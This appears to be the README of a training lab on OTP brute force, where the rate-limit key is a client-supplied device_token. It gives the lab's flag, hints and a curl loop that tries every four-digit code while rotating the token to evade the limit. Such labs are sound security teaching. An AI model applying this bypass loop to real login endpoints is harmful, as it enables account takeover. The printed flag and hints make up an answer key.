# OTP Brute Force — Hard (Client-Supplied Rate-Limit Key)
**Port:** 10103 | **Stack:** Node.js

## Real-World Context
$12,000 bug bounty (June 2025): "I found an interesting parameter in the POST request, which I'll call RAREPARA. This parameter was responsible for enforcing the rate limit." Rotating it bypassed the limit entirely.

## Objective
Per-account, per-device limit of 5 attempts. The `device_token` field in the request IS the rate-limit key — and it's client-supplied.
Flag: `FLAG{otp_bruteforce_hard_ok}`

## Hints
1. Login and visit `/otp?user=jdoe` — note the `device_token` field in the form.
2. After 5 wrong guesses, you get blocked for that `device_token`.
3. Change `device_token` to any new value — fresh counter.

## Burp / Curl Hints
```bash
curl -X POST http://localhost:10103/login -d "username=jdoe&password=letmein"
# note OTP from server console, then:
for code in $(seq -w 0 9999); do
  r=$(curl -s -X POST http://localhost:10103/verify-otp \
    -d "username=jdoe&otp=$code&device_token=dev-$code")
  echo "$r" | grep -q FLAG && echo "HIT: $code" && break
done
```
